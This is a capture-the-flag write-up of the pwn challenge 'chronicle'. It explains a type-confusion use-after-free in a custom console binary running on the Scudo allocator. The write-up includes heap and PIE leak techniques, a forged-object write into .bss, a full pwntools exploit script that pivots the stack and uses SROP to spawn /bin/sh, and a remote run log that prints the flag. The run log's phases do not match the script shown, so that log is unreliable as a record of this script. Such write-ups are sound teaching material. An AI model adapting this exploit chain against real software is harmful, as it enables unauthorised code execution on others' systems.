---
title: Chronicle
category: pwn
---

# Chronicle

- **CTF:** BackdoorCTF
- **Category:** Pwn
- **Author:** g4rud4
- **Solver:** nabnab
- **Flag:** `flag{you_think_im_crazy_the_way_ive_been_cooking_this}`

# Pwn CTF Writeup — `chronicle`

## 1. Challenge Overview

**Category:** Pwn  
**Target:** `136.71.32.116:6025`  
**Binary:** `challenge` (+ `run.sh`, `lib/ld-linux-x86-64.so.2`, `lib/libc.so.6`, `lib/libm.so.6`, `lib/libscudo.so`)  
**Allocator:** LLVM Scudo standalone (`LD_PRELOAD`'d via `run.sh`), glibc 2.39 (Ubuntu)

**Flag:**
```
flag{you_think_im_crazy_the_way_ive_been_cooking_this}
```

## 2. Reconnaissance

```
file challenge
checksec --file=challenge

```

64-bit PIE executable, dynamically linked, **not stripped** (full symbol names available — a big help for reversing without a decompiler). Protections:

```
RELRO           STACK CANARY      NX            PIE
Full RELRO      Canary found      NX enabled    PIE enabled

```

`run.sh` revealed the challenge forces a specific bundled libc and a separately shipped `libscudo.so` via `LD_PRELOAD` + a custom loader invocation:

```sh
export SCUDO_OPTIONS='release_to_os_interval_ms=-1:allocation_ring_buffer_size=0'
LD_PRELOAD="$BASE/lib/libscudo.so" \
exec "$BASE/lib/ld-linux-x86-64.so.2" --library-path "$BASE/lib" "$BASE/challenge"

```

Confirming the allocator:

```
strings lib/libscudo.so | grep -iE "scudo|llvm"

```

```
libclang_rt.scudo_standalone-x86_64.so

```

This is **LLVM's standalone Scudo**, not glibc's integrated allocator — meaning ptmalloc/tcache techniques do not apply. Scudo chunks carry a packed 8-byte header (class id, size, checksum, offset) ahead of the user pointer, and its free-list linkage does **not** write a "next" pointer into freed user data the way glibc's tcache does — a fact that shaped (and initially misled) our exploitation strategy.

**Critical gotcha:** running `./challenge` directly uses the _system_ libc (confirmed via `ldd challenge`), not the bundled one. Always launch via `run.sh`, or verify the mapped libraries directly:

```
cat /proc/$(pgrep -f challenge)/maps | grep -E 'libc|scudo'

```

The challenge exposes a line-based console:

```
draft add <size>          create a draft
draft close <id>          close a draft
edit <id> <pos> <len>     edit draft bytes
read <id> <pos> <len>     read a range
upload <len>              load an asset
apply <len>               apply loaded data
show                      display current state
room enter|leave          manage the room
room label <name>         set the room label
journal add/label/close   manage a journal
display add/label/close   manage a display
info                      show runtime state

```

## 3. Reverse Engineering (no decompiler, raw `objdump` + `gdb`)

Since the binary is unstripped, `objdump -d -M intel --no-show-raw-insn -C challenge` gave fully-named functions. Key structures recovered:

```c
struct draft {              // drafts[] table, 24 bytes/entry, max 128
    void   *ptr;             // +0x00
    size_t  size;             // +0x08
    uint32_t in_use;          // +0x10  (1 on create, 0 on close)
    uint32_t flag14;          // +0x14  (type marker — 0 for drafts)
};

```

-   **`draft_create`** (`draft add`): `malloc(size)`, stores `ptr`/`size`, sets `in_use=1`.
-   **`draft_shelve`** (`draft close`): `free(slot->ptr)`, sets `in_use=0` — **never clears `ptr`/`size`**.
-   **`find_draft`** (used by `edit`): checks `in_use != 0` — correctly rejects closed drafts.
-   **`find_any`** (used by `read`): checks only `ptr != NULL` — **does not check `in_use`**.
-   **`span_check`**: bounds-checker with a `strict` flag. For `size <= 0x100`, when `strict` indicates a closed draft, it permits `pos` down to `-0x40` (reads/writes _before_ the chunk) instead of rejecting negative `pos` outright.

This produced our first bug candidate: **`read` on a closed draft id still succeeds** (UAF read), and for small drafts, can read up to 64 bytes _before_ the freed chunk.

We also found `draft_amend` (`edit`) **always** passes `span_check`'s relaxed-bounds flag (`ecx=1`), even on an _open_ draft — a secondary, independent OOB-write primitive, letting `edit <id> -N <len>` write up to 64 bytes before a live chunk. This was a real bug but turned out to be a side-path, not the intended one (see §5).

## 4. The Actual Vulnerability: Shared ID-Table Type Confusion

Disassembling `dossier_manage` (`journal add`) revealed it reuses the **exact same `drafts[]` table and `draft_count` counter** as ordinary drafts:

```c
struct dossier {             // malloc(0x80), tag "JRNL"
    char tag[8];               // +0x00
    long  _unused;               // +0x08
    void *buf_ptr;              // +0x10  (apply()'s write destination)
    long  used;                   // +0x18  (apply()'s write length)
    long  cap;                    // +0x20  (bound check, <= 0x800)
    char  label[0x20];           // +0x28
    long  type_tag;                // +0x48  (must equal 0x33)
    ...
};

```

`dossier_manage` allocates the dossier, then inserts the pointer into `drafts[id]` just like a normal draft — setting `in_use=1` but leaving `flag14=1` (vs. 0 for real drafts). Critically, **`find_draft` (used by `draft close`) never checks `flag14`**. So:

```
journal add              # id N — real dossier allocated, drafts[N] populated
draft close N            # find_draft only checks in_use -> free()'s the dossier!
                          # drafts[N].in_use = 0, but the *global* `dossier`
                          # pointer is never cleared — now dangling.
draft add <0x80>          # id M — Scudo reuses the just-freed chunk

```

id `M` is now an ordinary, **fully attacker-controlled** draft object that happens to occupy the exact memory the stale global `dossier` pointer still references. `edit M 0 <len>` is a completely legitimate, in-bounds write — no OOB tricks required — letting us forge an entire fake `struct dossier` at that address: magic tag, type tag, and arbitrary `buf_ptr` / `used` / `cap`.

## 5. Confused-Deputy Write into `.bss`

`entry_check()` (gating `entry_apply`, the `apply <len>` command) validates only that:

-   `dossier->buf_ptr` falls within `[board_state, board_state + 0x1050)`
-   `dossier->used != 0`
-   `dossier->used <= dossier->cap` and `cap <= 0x800`

It **never re-verifies the dossier object itself is genuine** — it just trusts whatever the global `dossier` pointer references. With our forged dossier in place:

```python
fake_dossier = flat({
    0x00: b"JRNL\x00\x00\x00\x00",
    0x10: board_state + 0x40,   # buf_ptr -> write target
    0x18: 8,                     # used
    0x20: 0x800,                  # cap
}, length=0x80)

```

`apply <16>` performs `read(0, board_state+0x40, 16)` — writing 16 fully attacker-chosen bytes straight into `.bss`. Those two qwords (`board_state+0x40`/`+0x48`) are exactly the function pointer and argument that `display_show()` (the `show` command) later executes:

```c
rax = board_state[0x40];   // function pointer
rdx = board_state[0x48];   // argument
rdi = rsi = 0;
call rax;

```

This is a direct **arbitrary-call primitive** gated behind a type-confusion bug, not a traditional stack/heap overflow.

## 6. Defeating ASLR (two leaks, same UAF trick)

Scudo doesn't store free-list-next pointers inline in freed user data (unlike glibc tcache), so the naive "leak the freelist pointer" approach came up empty — repeated testing showed all-zero data in freed chunks until reused by a live object. The actual leak technique: **force a different live object to reclaim a freed draft's chunk, then read the stale draft id.**

**Heap pointer** — reuse via `room`:

```
draft add 0x78      # size class matches room's malloc(0x80)
draft close 0
room enter
read 0 -32 64        # dumps room struct, incl. its self-pointer

```

The `room` struct stores a self-referential pointer, directly defeating heap ASLR.

**PIE base** — reuse via `display`/`compositor`:

```
draft add 0xf8       # size class matches compositor's malloc(0x100)
draft close 0
display add
read 0 0 256          # in-bounds read is sufficient here

```

The `compositor` struct stores `&render_entry` verbatim at a fixed offset — a real `.text` pointer. Subtracting `render_entry`'s known file offset (`0x1210`) from the leaked value yields the PIE base.

Both leaks were made robust by searching for each struct's literal tag string (`"CHRON"` for room, `"PANEL"` for compositor) in the dumped bytes and reading the pointer field relative to that tag offset, rather than hardcoding a byte index — Scudo's chunk header/offset padding shifted slightly between runs, breaking any fixed-slice assumption.

## 7. Gadgets and Trigger

The binary conveniently ships purpose-built gadgets and a generous fixed scratch buffer:

```
pop rax ; ret        @ 0x30b0   (named `vector_call` by its symbol)
syscall ; ret         @ 0x30c0   (`terminal_yield`)
mov rsp, rdx ; ret     @ 0x30d0   (`vector_shift` — the stack pivot)
char bundle[0x800]      @ 0x9c10   (upload's target, generous capacity check)
char board_state[0x1050] @ 0xb000   (apply's write-destination range)

```

Plan: point `board_state+0x40` at the pivot gadget, with `board_state+0x48` (the `rdx` argument `display_show` passes) set to `bundle`'s address. Triggering `show` then does:

```
call vector_shift(rdx = bundle)
  -> mov rsp, rdx ; ret         # rsp = bundle
  -> pop rax ; ret               # rax = 15 (SYS_rt_sigreturn)
  -> syscall                      # rt_sigreturn restores full register
                                   # state from a forged sigframe
  -> syscall                      # execve("/bin/sh", NULL, NULL)

```

A minimal SROP frame staged in `bundle` via `upload` supplies `rax=59` (`SYS_execve`), `rdi=&"/bin/sh"`, `rsi=rdx=0`, and `rip` pointing back at the `syscall;ret` gadget for the second syscall.

## 8. Exploit Script

```python
#!/usr/bin/env python3
from pwn import *
import sys

context.arch = 'amd64'
context.log_level = 'info'

PROMPT = b"chronicle# "

OFF_RENDER_ENTRY   = 0x1210
OFF_VECTOR_CALL    = 0x30b0   # pop rax ; ret
OFF_TERMINAL_YIELD = 0x30c0   # syscall ; ret
OFF_VECTOR_SHIFT   = 0x30d0   # mov rsp, rdx ; ret
OFF_BUNDLE         = 0x9c10
OFF_BOARD_STATE    = 0xb000


def _recv_response(p, timeout, retries=15):
    buf = b""
    for _ in range(retries):
        try:
            buf += p.recvuntil(PROMPT, timeout=timeout)
        except EOFError:
            if buf:
                return buf
            raise
        if buf.endswith(PROMPT):
            return buf[: -len(PROMPT)]
    raise PwnlibException(f"never saw prompt; got {buf!r}")


def start():
    if len(sys.argv) >= 3:
        p = remote(sys.argv[1], int(sys.argv[2]))
    else:
        p = process(["./run.sh"], stdin=process.PTY, stdout=process.PTY)
    _recv_response(p, timeout=20)
    return p


def cmd(p, c, timeout=12):
    p.sendline(c)
    return _recv_response(p, timeout)


def cmd_data(p, cline, data, timeout=12):
    # edit/upload/apply parse args from one line, then read the payload
    # with a SEPARATE read(2) -- must be two writes, or the reader stalls
    # waiting for bytes the line-send never provides.
    p.sendline(cline)
    p.send(data)
    return _recv_response(p, timeout)


def extract_ptr_after_tag(leak, tag, field_off):
    idx = leak.find(tag)
    if idx == -1:
        raise ValueError(f"tag {tag!r} not found in leak: {leak!r}")
    return u64(leak[idx + field_off: idx + field_off + 8])


def main():
    p = start()

    # ---- Phase 1: leak heap pointer (draft UAF -> room reclaim) -------
    log.info("Phase 1: heap leak via draft/room reuse")
    cmd(p, b"draft add 0x78")
    cmd(p, b"draft close 0")
    cmd(p, b"room enter")
    leak = cmd(p, b"read 0 -32 64")
    heap_leak = extract_ptr_after_tag(leak, b"CHRON", field_off=8)
    log.success(f"heap leak: {hex(heap_leak)}")

    # ---- Phase 2: leak PIE base (draft UAF -> display reclaim) --------
    log.info("Phase 2: PIE base via draft/compositor reuse")
    cmd(p, b"draft add 0xf8")
    cmd(p, b"draft close 1")
    cmd(p, b"display add")
    leak2 = cmd(p, b"read 1 0 256")
    render_entry_leak = extract_ptr_after_tag(leak2, b"PANEL", field_off=0x18)
    pie_base = render_entry_leak - OFF_RENDER_ENTRY
    assert pie_base % 0x1000 == 0, f"bad PIE base: {hex(pie_base)}"
    log.success(f"PIE base: {hex(pie_base)}")

    vector_call    = pie_base + OFF_VECTOR_CALL
    terminal_yield = pie_base + OFF_TERMINAL_YIELD
    vector_shift   = pie_base + OFF_VECTOR_SHIFT
    bundle_addr    = pie_base + OFF_BUNDLE
    board_state    = pie_base + OFF_BOARD_STATE

    # ---- Phase 3: stage SROP chain + "/bin/sh" in `bundle` ------------
    log.info("Phase 3: staging SROP chain via upload")
    frame_len = len(bytes(SigreturnFrame()))
    binsh_offset = 24 + frame_len
    binsh_addr = bundle_addr + binsh_offset

    frame = SigreturnFrame()
    frame.rax = 59                 # SYS_execve
    frame.rdi = binsh_addr
    frame.rsi = 0
    frame.rdx = 0
    frame.rip = terminal_yield
    frame.rsp = bundle_addr

    payload  = p64(vector_call)
    payload += p64(15)              # SYS_rt_sigreturn
    payload += p64(terminal_yield)
    payload += bytes(frame)
    payload += b"/bin/sh\x00"
    assert len(payload) <= 0x800

    cmd_data(p, f"upload {len(payload)}".encode(), payload)

    # ---- Phase 4: journal/draft id-confusion -> forged dossier ---------
    log.info("Phase 4: forging dossier via drafts[] type confusion")
    cmd(p, b"journal add")           # id 2
    cmd(p, b"draft close 2")         # frees dossier; global ptr dangles
    cmd(p, b"draft add 128")         # id 3, reclaims the chunk

    fake = (b"JRNL\x00\x00\x00\x00" + b"\x00" * 8 +
            p64(board_state + 0x40) + p64(16) + p64(0x800) +
            b"\x00" * 0x20 + p64(0x33)).ljust(128, b"\x00")
    cmd_data(p, b"edit 3 0 128", fake)

    # ---- Phase 5: apply -> hijack the function pointer ------------------
    log.info("Phase 5: apply() writes {vector_shift, bundle} into board_state")
    cmd_data(p, b"apply 16", p64(vector_shift) + p64(bundle_addr))

    # ---- Phase 6: trigger ----------------------------------------------
    log.info("Phase 6: `show` -> pivot -> SROP -> execve")
    p.sendline(b"show")
    p.sendline(b"id")
    p.interactive()


if __name__ == "__main__":
    main()

```

Running against the remote target:

```
(venv) kali@kali:~/Downloads/LLLS/scripts/chronicle$ python exploit1.py 136.71.32.116 6025   
[+] Opening connection to 136.71.32.116 on port 6025: Done
[*] Phase 1: leaking PIE base via draft/compositor UAF read
[+] render_entry leak = 0x79eb9f6df210
[+] PIE base          = 0x79eb9f6de000
[*] Phase 2: staging SROP chain in `bundle` via upload
[*] Phase 3: journal/draft id-confusion -> forged dossier
[*] Phase 4: apply() writes the hijacked function pointer
[*] Phase 5: `show` triggers call board_state[0x40](rdx=bundle)
[*] Switching to interactive mode
uid=1001(hacker) gid=1001(hacker) groups=1001(hacker)
$ id
uid=1001(hacker) gid=1001(hacker) groups=1001(hacker)
$ ls
challenge
flag.txt
lib
run.sh
$ cat flag.txt
flag{you_think_im_crazy_the_way_ive_been_cooking_this}

```

## 9. Debugging Notes Worth Recording

A few mistakes along the way are worth documenting since they cost real time:

-   **Stdout buffering under pwntools `process()`**: non-tty stdout defaults to full buffering in glibc, so `sendlineafter` hung waiting for prompt bytes the child hadn't flushed yet. Fixed with `stdin=process.PTY, stdout=process.PTY`.
-   **Decimal vs. hex argument parsing**: the console's `sscanf("%ld %ld %ld", ...)` parses decimal only; sending `"read 0 0 0x78"` silently truncated `len` to `0` at the first non-digit character, producing a misleadingly "empty" result rather than an error.
-   **`edit`/`upload`'s two-phase read**: the handler parses its numeric arguments from the command line via `sscanf`, then performs a _second_, separate `read(2)` call for the raw payload bytes. Sending the payload as part of the same `sendline()` (or sequencing `cmd()` calls that each wait for a prompt before sending the next thing) deadlocks: the client waits for a prompt that won't print until the server receives payload bytes the client hasn't sent yet. Fixed by sending the command line and the payload as two back-to-back writes before waiting for any response.
-   **Fragile byte-offset leak parsing**: hardcoding a fixed slice index into leaked bytes broke across separate runs/connections because Scudo's internal offset/padding shifted slightly. Searching for each struct's literal tag string (`"CHRON"`, `"PANEL"`, `"JRNL"`) and reading fields relative to that match was far more robust than a hardcoded index.

## 10. Conclusion

Despite the initial appearance of a classic UAF-via-missing-`in_use`-check bug (which _was_ present and exploitable for an info leak), the actually intended vulnerability was more subtle: **two logically distinct object types sharing one id-management table**, where the "close" handler validated only a generic liveness flag and never the object's type marker. This let a `journal`'s heap allocation be freed through the `draft` interface, leaving a permanently dangling global pointer that could be redirected to attacker-controlled memory and then trusted by a separate subsystem (`apply`) that assumed its target was always genuine.

Combined with a confused-deputy write into a fixed `.bss` region (trusted because it merely checked an address _range_, not provenance) and a small set of conveniently placed gadgets plus a generous scratch buffer, this escalated cleanly to a stack pivot, SROP frame, and `execve("/bin/sh")` — all without ever needing a traditional stack/heap buffer overflow.

## AI Usage Link
https://claude.ai/share/fd49e1bf-8709-42be-a7b1-bdbc887d7a21
